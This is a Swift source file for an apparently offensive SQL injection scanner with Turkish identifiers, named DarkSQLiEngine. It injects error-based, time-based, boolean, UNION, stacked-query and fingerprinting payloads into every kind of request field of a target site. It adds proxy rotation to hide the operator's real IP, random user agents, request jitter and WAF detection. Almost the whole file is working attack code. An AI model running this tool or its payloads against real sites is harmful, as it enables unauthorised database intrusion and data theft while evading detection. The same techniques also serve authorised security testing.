import Foundation

// MARK: - Modeller

enum SQLiSiddet: String, CaseIterable, Identifiable {
    case hafif = "Hafif"
    case orta = "Orta"
    case agresif = "Agresif"
    var id: String { rawValue }
}

enum SQLiNoktaTuru: String, CaseIterable, Identifiable {
    case get = "GET Parametresi"
    case post = "POST Form"
    case json = "JSON Alanı"
    case xml = "XML Gövdesi"
    case cookie = "Cookie"
    case header = "HTTP Header"
    case path = "URL Path"
    case multipart = "Multipart Form"
    var id: String { rawValue }
}

enum SQLiProxyTuru: String, CaseIterable, Identifiable {
    case http = "HTTP"
    case https = "HTTPS"
    var id: String { rawValue }
}

struct SQLiProxyGirisi: Identifiable, Hashable {
    let id = UUID()
    var tur: SQLiProxyTuru
    var host: String
    var port: Int
    var kullaniciAdi: String
    var parola: String

    var anahtar: String { "\(tur.rawValue)|\(host)|\(port)|\(kullaniciAdi)" }
}

struct SQLiProxyYapilandirma {
    var etkin: Bool = false
    var girisler: [SQLiProxyGirisi] = []
    var rotasyonModu: Bool = true

    static let devreDisi = SQLiProxyYapilandirma()
}

/// Ham metin proxy listesini satır satır ayrıştırır. Geçersiz satırlar atlanır.
/// Desteklenen formatlar:
///   host:port
///   host:port:kullanici:parola
///   host(port)
///   host(port):kullanici:parola
///   http(s)://[kullanici:parola@]host:port
///   http(s)://[kullanici:parola@]host(port)
enum SQLiProxyAyristirici {
    static func listedenAyristir(_ metin: String) -> [SQLiProxyGirisi] {
        metin.split(separator: "\n")
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty && !$0.hasPrefix("#") }
            .compactMap { satiriAyristir($0) }
    }

    static func satiriAyristir(_ satirHam: String) -> SQLiProxyGirisi? {
        var satir = satirHam
        var tur: SQLiProxyTuru = .http

        if satir.lowercased().hasPrefix("https://") {
            tur = .https
            satir = String(satir.dropFirst("https://".count))
        } else if satir.lowercased().hasPrefix("http://") {
            tur = .http
            satir = String(satir.dropFirst("http://".count))
        }

        var kullaniciAdi = ""
        var parola = ""
        if let atIndex = satir.lastIndex(of: "@") {
            let kimlikKismi = String(satir[satir.startIndex..<atIndex])
            satir = String(satir[satir.index(after: atIndex)...])
            let kimlikParcalari = kimlikKismi.split(separator: ":", maxSplits: 1).map(String.init)
            kullaniciAdi = kimlikParcalari.first ?? ""
            parola = kimlikParcalari.count > 1 ? kimlikParcalari[1] : ""
        }

        // Yeni format: host(port) veya host(port):kullanici:parola
        if let parantezAcIndex = satir.firstIndex(of: "("),
           let parantezKapaIndex = satir.firstIndex(of: ")"),
           parantezAcIndex < parantezKapaIndex {
            let host = String(satir[satir.startIndex..<parantezAcIndex]).trimmingCharacters(in: .whitespaces)
            let portMetni = String(satir[satir.index(after: parantezAcIndex)..<parantezKapaIndex])
            guard let port = Int(portMetni), !host.isEmpty else { return nil }

            if kullaniciAdi.isEmpty {
                let kalan = String(satir[satir.index(after: parantezKapaIndex)...])
                if kalan.hasPrefix(":") {
                    let kimlikParcalari = kalan.dropFirst().split(separator: ":").map(String.init)
                    if kimlikParcalari.count >= 2 {
                        kullaniciAdi = kimlikParcalari[0]
                        parola = kimlikParcalari[1]
                    }
                }
            }
            return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
        }

        // Eski format: host:port veya host:port:kullanici:parola
        let parcalar = satir.split(separator: ":").map(String.init)
        guard parcalar.count >= 2, let port = Int(parcalar[1]) else { return nil }
        let host = parcalar[0]
        guard !host.isEmpty else { return nil }

        if kullaniciAdi.isEmpty, parcalar.count >= 4 {
            kullaniciAdi = parcalar[2]
            parola = parcalar[3]
        }

        return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
    }
}

struct SQLiEnjeksiyonNoktasi {
    let ad: String
    let tur: SQLiNoktaTuru
    let orijinalDeger: String
}

struct SQLiHedefYapilandirma {
    var urlMetni: String
    var yontem: String = "GET"
    var postAlanlari: [String: String] = [:]
    var jsonGovdesi: String = ""
    var xmlGovdesi: String = ""
    var cookieler: [String: String] = [:]
    var ekBasliklar: [String: String] = [:]
    var multipartAlanlari: [String: String] = [:]
    var siddet: SQLiSiddet = .orta
    var istekArasiGecikmeMs: UInt64 = 250
    var proxy: SQLiProxyYapilandirma = .devreDisi
}

struct SQLiFinding: Identifiable {
    let id = UUID()
    let parametre: String
    let konum: String
    let tip: String
    let detay: String
    let risk: String
    let dbms: String?
    let payload: String
}

// MARK: - Proxy kimlik doğrulama

private final class DarkSQLiProxyYetkilendirici: NSObject, URLSessionTaskDelegate {
    let kullaniciAdi: String
    let parola: String

    init(kullaniciAdi: String, parola: String) {
        self.kullaniciAdi = kullaniciAdi
        self.parola = parola
    }

    func urlSession(_ session: URLSession, task: URLSessionTask,
                     didReceive challenge: URLAuthenticationChallenge,
                     completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        let yontem = challenge.protectionSpace.authenticationMethod
        guard challenge.previousFailureCount == 0, !kullaniciAdi.isEmpty,
              yontem == NSURLAuthenticationMethodHTTPBasic ||
              yontem == NSURLAuthenticationMethodNTLM ||
              yontem == NSURLAuthenticationMethodHTTPDigest else {
            completionHandler(.performDefaultHandling, nil)
            return
        }
        let kimlik = URLCredential(user: kullaniciAdi, password: parola, persistence: .forSession)
        completionHandler(.useCredential, kimlik)
    }
}

// MARK: - Motor

actor DarkSQLiEngine {

    private let azamiGovdeBayt = 3_000_000

    private let kullaniciAjanlari = [
        "DarkTools-SQLi/2.2",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"
    ]

    private let hataImzalari: [(desen: String, dbms: String)] = [
        ("sql syntax", "MySQL/MariaDB"),
        ("mysql_fetch", "MySQL"),
        ("you have an error in your sql", "MySQL"),
        ("warning: mysql", "MySQL"),
        ("unclosed quotation mark", "SQL Server"),
        ("sqlite3::", "SQLite"),
        ("postgresql", "PostgreSQL"),
        ("ora-01756", "Oracle"),
        ("ora-00933", "Oracle"),
        ("odbc sql server driver", "SQL Server"),
        ("microsoft sql native client", "SQL Server"),
        ("sqlstate", "Genel SQL"),
        ("pg_query", "PostgreSQL"),
        ("mysqli_", "MySQL"),
        ("supplied argument is not a valid mysql", "MySQL"),
        ("syntax error at or near", "PostgreSQL"),
        ("unterminated quoted string", "SQLite/Genel"),
        ("quoted string not properly terminated", "Oracle"),
        ("sql command not properly ended", "Oracle"),
        ("npgsql.", "PostgreSQL"),
        ("sqlexception", "Genel SQL")
    ]

    private let hataPayloadlari = ["'", "\"", "' OR '1'='1", "\"--", "' OR 1=1--", "'))", "';", "`"]

    private let zamanPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' OR SLEEP(6)-- -"),
        ("PostgreSQL", "'; SELECT pg_sleep(6)-- -"),
        ("SQL Server", "'; WAITFOR DELAY '0:0:6'-- -"),
        ("Oracle", "' OR 1=DBMS_LOCK.SLEEP(6)-- -")
    ]
    private let zamanEsigiSaniye: Double = 5.0
    private let zamanOlcumTekrari = 2

    private let dbmsFingerprintPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' AND @@version IS NOT NULL-- -"),
        ("PostgreSQL", "' AND version() IS NOT NULL-- -"),
        ("SQL Server", "' AND @@version IS NOT NULL-- -"),
        ("Oracle", "' AND (SELECT banner FROM v$version WHERE rownum=1) IS NOT NULL-- -")
    ]

    private var dogrulanmisProxyler: [SQLiProxyGirisi] = []
    private var oturumOnbellek: [String: URLSession] = [:]
    private var yetkilendiriciOnbellek: [String: DarkSQLiProxyYetkilendirici] = [:]

    private func oturumGetir(_ giris: SQLiProxyGirisi) -> URLSession {
        if let mevcut = oturumOnbellek[giris.anahtar] { return mevcut }

        let yapi = URLSessionConfiguration.ephemeral
        yapi.timeoutIntervalForRequest = 20

        var proxySozlugu: [AnyHashable: Any] = [:]
        switch giris.tur {
        case .http:
            proxySozlugu["HTTPEnable"] = true
            proxySozlugu["HTTPProxy"] = giris.host
            proxySozlugu["HTTPPort"] = giris.port
        case .https:
            proxySozlugu["HTTPSEnable"] = true
            proxySozlugu["HTTPSProxy"] = giris.host
            proxySozlugu["HTTPSPort"] = giris.port
        }
        yapi.connectionProxyDictionary = proxySozlugu

        let yeniOturum: URLSession
        if !giris.kullaniciAdi.isEmpty {
            let yeniYetkilendirici = DarkSQLiProxyYetkilendirici(kullaniciAdi: giris.kullaniciAdi, parola: giris.parola)
            yetkilendiriciOnbellek[giris.anahtar] = yeniYetkilendirici
            yeniOturum = URLSession(configuration: yapi, delegate: yeniYetkilendirici, delegateQueue: nil)
        } else {
            yeniOturum = URLSession(configuration: yapi, delegate: nil, delegateQueue: nil)
        }
        oturumOnbellek[giris.anahtar] = yeniOturum
        return yeniOturum
    }

    private func secilenOturum(_ proxy: SQLiProxyYapilandirma) -> URLSession? {
        guard proxy.etkin else { return .shared }
        guard !dogrulanmisProxyler.isEmpty else { return nil }
        let secilenGiris = proxy.rotasyonModu
            ? (dogrulanmisProxyler.randomElement() ?? dogrulanmisProxyler[0])
            : dogrulanmisProxyler[0]
        return oturumGetir(secilenGiris)
    }

    private func proxyListesiniDogrula(girisler: [SQLiProxyGirisi], hedefURL: String,
                                        ilerleme: @escaping (String) -> Void) async -> [SQLiProxyGirisi] {
        guard let url = URL(string: hedefURL) else { return [] }
        var calisanlar: [SQLiProxyGirisi] = []

        for (index, giris) in girisler.enumerated() {
            ilerleme("Proxy doğrulanıyor (\(index + 1)/\(girisler.count)): \(giris.host):\(giris.port)")
            let oturum = oturumGetir(giris)
            var istek = URLRequest(url: url)
            istek.httpMethod = "HEAD"
            istek.timeoutInterval = 8
            do {
                let (_, yanit) = try await oturum.data(for: istek)
                if (yanit as? HTTPURLResponse) != nil {
                    calisanlar.append(giris)
                }
            } catch {
                continue
            }
        }
        return calisanlar
    }

    // MARK: - Ana akış

    func taramayiBaslat(yapilandirma: SQLiHedefYapilandirma,
                         ilerleme: @escaping (String) -> Void) async -> [SQLiFinding] {
        var bulgular: [SQLiFinding] = []
        dogrulanmisProxyler = []
        oturumOnbellek = [:]
        yetkilendiriciOnbellek = [:]

        if yapilandirma.proxy.etkin {
            guard !yapilandirma.proxy.girisler.isEmpty else {
                ilerleme("veri yok (proxy etkin ama liste boş, gerçek IP'yi korumak için tarama başlatılmadı)")
                return bulgular
            }
            ilerleme("Proxy listesi doğrulanıyor (gerçek IP korunuyor)...")
            dogrulanmisProxyler = await proxyListesiniDogrula(
                girisler: yapilandirma.proxy.girisler,
                hedefURL: yapilandirma.urlMetni,
                ilerleme: ilerleme
            )
            guard !dogrulanmisProxyler.isEmpty else {
                ilerleme("veri yok (listedeki hiçbir proxy çalışmadı, gerçek IP'yi korumak için tarama başlatılmadı)")
                return bulgular
            }
            ilerleme("\(dogrulanmisProxyler.count)/\(yapilandirma.proxy.girisler.count) proxy çalışıyor, tarama başlıyor.")
        }

        guard let temelBilesenler = URLComponents(string: yapilandirma.urlMetni) else { return bulgular }

        var noktalar: [SQLiEnjeksiyonNoktasi] = []

        if let sorgular = temelBilesenler.queryItems {
            for s in sorgular {
                noktalar.append(SQLiEnjeksiyonNoktasi(ad: s.name, tur: .get, orijinalDeger: s.value ?? "1"))
            }
        }

        let yolParcalari = temelBilesenler.path.split(separator: "/").map(String.init)
        for (i, parca) in yolParcalari.enumerated() {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: "yol[\(i)]", tur: .path, orijinalDeger: parca))
        }

        for (ad, deger) in yapilandirma.postAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .post, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.cookieler {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .cookie, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.ekBasliklar {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .header, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.multipartAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .multipart, orijinalDeger: deger))
        }
        if !yapilandirma.jsonGovdesi.isEmpty {
            noktalar.append(contentsOf: jsonAlanlariniCikar(yapilandirma.jsonGovdesi))
        }
        if !yapilandirma.xmlGovdesi.isEmpty {
            noktalar.append(contentsOf: xmlAlanlariniCikar(yapilandirma.xmlGovdesi))
        }

        guard !noktalar.isEmpty else { return bulgular }

        if let ilkNokta = noktalar.first,
           let ilkIstek = istekUretVeDoldur(nokta: ilkNokta, yeniDeger: ilkNokta.orijinalDeger,
                                             temelBilesenler: temelBilesenler, yapilandirma: yapilandirma),
           let sonuc = await istekGonderDetayli(ilkIstek, yapilandirma: yapilandirma) {
            if let waf = wafImzasiVarMi(basliklar: sonuc.basliklar, govde: sonuc.govde) {
                bulgular.append(SQLiFinding(parametre: "-", konum: "Genel", tip: "WAF Tespiti",
                                             detay: "\(waf) algılandı, sonuçlar filtrelenmiş/engellenmiş olabilir",
                                             risk: "Bilgi", dbms: nil, payload: "-"))
            }
        }

        for nokta in noktalar {
            if Task.isCancelled {
                ilerleme("Tarama iptal edildi.")
                break
            }
            ilerleme("Test ediliyor (\(nokta.tur.rawValue)): \(nokta.ad)")
            if let bulgu = await noktayiTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) {
                bulgular.append(bulgu)
            }
            try? await Task.sleep(nanoseconds: gecikmeHesapla(yapilandirma.istekArasiGecikmeMs))
        }

        return bulgular
    }

    private func gecikmeHesapla(_ temelMs: UInt64) -> UInt64 {
        guard temelMs > 0 else { return 0 }
        let jitter = UInt64.random(in: 0...(temelMs / 2 + 1))
        return (temelMs + jitter) * 1_000_000
    }

    // MARK: - JSON / XML alan çıkarımı

    private func jsonAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        guard let veri = govde.data(using: .utf8),
              let nesne = try? JSONSerialization.jsonObject(with: veri) as? [String: Any] else { return [] }
        return nesne.compactMap { anahtar, deger in
            guard let metinDeger = deger as? String ?? (deger as? NSNumber)?.stringValue else { return nil }
            return SQLiEnjeksiyonNoktasi(ad: anahtar, tur: .json, orijinalDeger: metinDeger)
        }
    }

    private func xmlAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        var sonuc: [SQLiEnjeksiyonNoktasi] = []
        let desen = try? NSRegularExpression(pattern: "<([a-zA-Z0-9_]+)>([^<]*)</\\1>")
        let aralik = NSRange(govde.startIndex..., in: govde)
        desen?.enumerateMatches(in: govde, range: aralik) { eslesme, _, _ in
            guard let eslesme, eslesme.numberOfRanges == 3,
                  let adAraligi = Range(eslesme.range(at: 1), in: govde),
                  let degerAraligi = Range(eslesme.range(at: 2), in: govde) else { return }
            sonuc.append(SQLiEnjeksiyonNoktasi(ad: String(govde[adAraligi]), tur: .xml, orijinalDeger: String(govde[degerAraligi])))
        }
        return sonuc
    }

    // MARK: - Nokta test algoritması

    private func noktayiTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {

        func istekUret(_ deger: String) -> URLRequest? {
            istekUretVeDoldur(nokta: nokta, yeniDeger: deger, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma)
        }
        func gonder(_ istek: URLRequest?) async -> (govde: String, durumKodu: Int)? {
            guard let sonuc = await istekGonderDetayli(istek, yapilandirma: yapilandirma) else { return nil }
            return (sonuc.govde, sonuc.durumKodu)
        }
        func sureOlc(_ istek: URLRequest?) async -> TimeInterval? {
            await yanitSuresi(istek, yapilandirma: yapilandirma)
        }

        for payload in hataPayloadlari {
            guard let istek = istekUret(nokta.orijinalDeger + payload) else { continue }
            guard let sonuc = await gonder(istek) else { continue }
            if let eslesme = hataImzasiVarMi(sonuc.govde) {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Error-based SQL Injection",
                                    detay: "İmza: \(eslesme.imza), HTTP: \(sonuc.durumKodu)",
                                    risk: "Yüksek", dbms: eslesme.dbms, payload: payload)
            }
            if sonuc.durumKodu == 500 {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Olası Error-based SQL Injection",
                                    detay: "Payload sunucu hatasına (HTTP 500) yol açtı, imza net değil",
                                    risk: "Orta", dbms: nil, payload: payload)
            }
        }

        var toplamSure: TimeInterval = 0
        var basariliOlcum = 0
        for _ in 0..<zamanOlcumTekrari {
            if let s = await sureOlc(istekUret(nokta.orijinalDeger)) { toplamSure += s; basariliOlcum += 1 }
        }
        if basariliOlcum > 0 {
            let temelSure = toplamSure / Double(basariliOlcum)
            for zp in zamanPayloadlari {
                guard let istek = istekUret(nokta.orijinalDeger + zp.payload) else { continue }
                let sure = await sureOlc(istek) ?? 0
                if sure - temelSure >= zamanEsigiSaniye {
                    return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                        tip: "Time-based kör SQL Injection",
                                        detay: "Gecikme: \(String(format: "%.1f", sure))sn (temel: \(String(format: "%.1f", temelSure))sn)",
                                        risk: "Yüksek", dbms: zp.dbms, payload: zp.payload)
                }
            }
        }

        if let normal1 = await gonder(istekUret(nokta.orijinalDeger)),
           let normal2 = await gonder(istekUret(nokta.orijinalDeger)),
           normal1.govde.count == normal2.govde.count,
           let dogru = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='1")),
           let yanlis = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='2")) {
            if dogru.govde.count == normal1.govde.count && yanlis.govde.count != normal1.govde.count {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Boolean-based kör SQL Injection",
                                    detay: "Doğru koşul normalle aynı (\(dogru.govde.count) bayt), yanlış koşul farklı (\(yanlis.govde.count) bayt)",
                                    risk: "Orta", dbms: nil, payload: "' AND '1'='1' / '1'='2'")
            }
        }

        guard yapilandirma.siddet != .hafif else { return nil }

        for sutunSayisi in 1...6 {
            let nullListesi = Array(repeating: "NULL", count: sutunSayisi).joined(separator: ",")
            let payload = "' UNION SELECT \(nullListesi)-- -"
            guard let istek = istekUret(nokta.orijinalDeger + payload) else { continue }
            guard let sonuc = await gonder(istek) else { continue }
            guard hataImzasiVarMi(sonuc.govde) == nil, sonuc.durumKodu == 200 else { continue }
            if let temel = await gonder(istekUret(nokta.orijinalDeger)), temel.govde != sonuc.govde {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Olası UNION-based SQL Injection",
                                    detay: "Sütun sayısı uyumu: \(sutunSayisi), hata vermeden yanıt değişti",
                                    risk: "Orta", dbms: nil, payload: payload)
            }
        }

        guard yapilandirma.siddet == .agresif else { return nil }

        let stackedPayload = "'; SELECT 1-- -"
        if let istek = istekUret(nokta.orijinalDeger + stackedPayload),
           let sonuc = await gonder(istek),
           let temel = await gonder(istekUret(nokta.orijinalDeger)),
           sonuc.durumKodu == 200, sonuc.govde != temel.govde, hataImzasiVarMi(sonuc.govde) == nil {
            return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                tip: "Olası Stacked Queries desteği",
                                detay: "İkinci ifade hata vermeden işlendi gibi görünüyor",
                                risk: "Orta", dbms: nil, payload: stackedPayload)
        }

        for aday in dbmsFingerprintPayloadlari {
            guard let normal = await gonder(istekUret(nokta.orijinalDeger)),
                  let istek = istekUret(nokta.orijinalDeger + aday.payload),
                  let sonuc = await gonder(istek) else { continue }
            if sonuc.durumKodu == 200 && sonuc.govde == normal.govde {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "DBMS Fingerprint (olası)",
                                    detay: "\(aday.dbms) söz dizimi hata vermeden kabul edildi",
                                    risk: "Düşük", dbms: aday.dbms, payload: aday.payload)
            }
        }

        return nil
    }

    // MARK: - İstek oluşturma

    private func istekUretVeDoldur(nokta: SQLiEnjeksiyonNoktasi, yeniDeger: String,
                                    temelBilesenler: URLComponents, yapilandirma: SQLiHedefYapilandirma) -> URLRequest? {
        var bilesenler = temelBilesenler
        var postAlanlari = yapilandirma.postAlanlari
        var cookieler = yapilandirma.cookieler
        var basliklar = yapilandirma.ekBasliklar
        var multipartAlanlari = yapilandirma.multipartAlanlari
        var jsonGovdesi = yapilandirma.jsonGovdesi
        var xmlGovdesi = yapilandirma.xmlGovdesi

        switch nokta.tur {
        case .get:
            bilesenler.queryItems = bilesenler.queryItems?.map { oge in
                oge.name == nokta.ad ? URLQueryItem(name: oge.name, value: yeniDeger) : oge
            }
        case .path:
            var parcalar = bilesenler.path.split(separator: "/").map(String.init)
            let temizAd = nokta.ad.replacingOccurrences(of: "yol[", with: "").replacingOccurrences(of: "]", with: "")
            if let index = Int(temizAd), index < parcalar.count {
                parcalar[index] = yeniDeger
            }
            bilesenler.path = "/" + parcalar.joined(separator: "/")
        case .post:
            postAlanlari[nokta.ad] = yeniDeger
        case .cookie:
            cookieler[nokta.ad] = yeniDeger
        case .header:
            basliklar[nokta.ad] = yeniDeger
        case .multipart:
            multipartAlanlari[nokta.ad] = yeniDeger
        case .json:
            jsonGovdesi = jsonAlaniGuncelle(jsonGovdesi, anahtar: nokta.ad, yeniDeger: yeniDeger)
        case .xml:
            xmlGovdesi = xmlAlaniGuncelle(xmlGovdesi, etiket: nokta.ad, yeniDeger: yeniDeger)
        }

        guard let url = bilesenler.url else { return nil }
        var istek = URLRequest(url: url)
        istek.timeoutInterval = 15
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.2", forHTTPHeaderField: "User-Agent")

        for (ad, deger) in basliklar { istek.setValue(deger, forHTTPHeaderField: ad) }

        if !cookieler.isEmpty {
            let cookieMetni = cookieler.map { "\($0.key)=\($0.value)" }.joined(separator: "; ")
            istek.setValue(cookieMetni, forHTTPHeaderField: "Cookie")
        }

        switch nokta.tur {
        case .json:
            istek.httpMethod = "POST"
            istek.setValue("application/json", forHTTPHeaderField: "Content-Type")
            istek.httpBody = jsonGovdesi.data(using: .utf8)
        case .xml:
            istek.httpMethod = "POST"
            istek.setValue("application/xml", forHTTPHeaderField: "Content-Type")
            istek.httpBody = xmlGovdesi.data(using: .utf8)
        case .multipart:
            istek.httpMethod = "POST"
            let sinir = "DarkToolsSinir\(UUID().uuidString.prefix(8))"
            istek.setValue("multipart/form-data; boundary=\(sinir)", forHTTPHeaderField: "Content-Type")
            istek.httpBody = multipartGovdeOlustur(alanlar: multipartAlanlari, sinir: String(sinir))
        case .post:
            istek.httpMethod = "POST"
            istek.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
            istek.httpBody = postAlanlari.map { "\($0.key)=\($0.value.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? "")" }.joined(separator: "&").data(using: .utf8)
        case .get, .path, .cookie, .header:
            istek.httpMethod = yapilandirma.yontem
        }

        return istek
    }

    private func jsonAlaniGuncelle(_ govde: String, anahtar: String, yeniDeger: String) -> String {
        guard let veri = govde.data(using: .utf8),
              var nesne = try? JSONSerialization.jsonObject(with: veri) as? [String: Any] else { return govde }
        nesne[anahtar] = yeniDeger
        guard let yeniVeri = try? JSONSerialization.data(withJSONObject: nesne),
              let yeniMetin = String(data: yeniVeri, encoding: .utf8) else { return govde }
        return yeniMetin
    }

    private func xmlAlaniGuncelle(_ govde: String, etiket: String, yeniDeger: String) -> String {
        let desen = "<\(etiket)>[^<]*</\(etiket)>"
        guard let regex = try? NSRegularExpression(pattern: desen) else { return govde }
        let aralik = NSRange(govde.startIndex..., in: govde)
        return regex.stringByReplacingMatches(in: govde, range: aralik, withTemplate: "<\(etiket)>\(yeniDeger)</\(etiket)>")
    }

    private func multipartGovdeOlustur(alanlar: [String: String], sinir: String) -> Data {
        var govde = Data()
        for (ad, deger) in alanlar {
            govde.append("--\(sinir)\r\n".data(using: .utf8)!)
            govde.append("Content-Disposition: form-data; name=\"\(ad)\"\r\n\r\n".data(using: .utf8)!)
            govde.append("\(deger)\r\n".data(using: .utf8)!)
        }
        govde.append("--\(sinir)--\r\n".data(using: .utf8)!)
        return govde
    }

    // MARK: - Ağ yardımcıları

    private func istekGonderDetayli(_ istek: URLRequest?, yapilandirma: SQLiHedefYapilandirma,
                                     denemeSayisi: Int = 2) async -> (govde: String, durumKodu: Int, basliklar: [String: String])? {
        guard let istek else { return nil }
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }

        for deneme in 0..<max(1, denemeSayisi) {
            do {
                let (veri, yanit) = try await oturum.data(for: istek)
                guard let httpYanit = yanit as? HTTPURLResponse else { return nil }
                let sinirliVeri = veri.count > azamiGovdeBayt ? veri.prefix(azamiGovdeBayt) : veri
                let govdeMetni = String(data: sinirliVeri, encoding: .utf8) ?? ""
                var basliklar: [String: String] = [:]
                for (anahtar, deger) in httpYanit.allHeaderFields {
                    if let a = anahtar as? String, let d = deger as? String { basliklar[a] = d }
                }
                return (govdeMetni, httpYanit.statusCode, basliklar)
            } catch {
                if deneme < denemeSayisi - 1 {
                    try? await Task.sleep(nanoseconds: 400_000_000)
                }
            }
        }
        return nil
    }

    private func yanitSuresi(_ istek: URLRequest?, yapilandirma: SQLiHedefYapilandirma) async -> TimeInterval? {
        guard let istek else { return nil }
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }
        let basla = Date()
        guard (try? await oturum.data(for: istek)) != nil else { return nil }
        return Date().timeIntervalSince(basla)
    }

    private func hataImzasiVarMi(_ govde: String) -> (imza: String, dbms: String)? {
        let kucuk = govde.lowercased()
        for (desen, dbms) in hataImzalari {
            if kucuk.contains(desen) { return (desen, dbms) }
        }
        return nil
    }

    private func wafImzasiVarMi(basliklar: [String: String], govde: String) -> String? {
        let kucukBasliklar = basliklar.reduce(into: [String: String]()) { $0[$1.key.lowercased()] = $1.value.lowercased() }
        if let sunucu = kucukBasliklar["server"] {
            if sunucu.contains("cloudflare") { return "Cloudflare" }
            if sunucu.contains("sucuri") { return "Sucuri" }
        }
        if kucukBasliklar["cf-ray"] != nil { return "Cloudflare" }
        if kucukBasliklar["x-sucuri-id"] != nil { return "Sucuri" }
        if kucukBasliklar["x-akamai-transformed"] != nil { return "Akamai" }
        let kucukGovde = govde.lowercased()
        if kucukGovde.contains("incapsula") { return "Imperva Incapsula" }
        if kucukGovde.contains("access denied") && kucukGovde.contains("mod_security") { return "ModSecurity" }
        return nil
    }
}
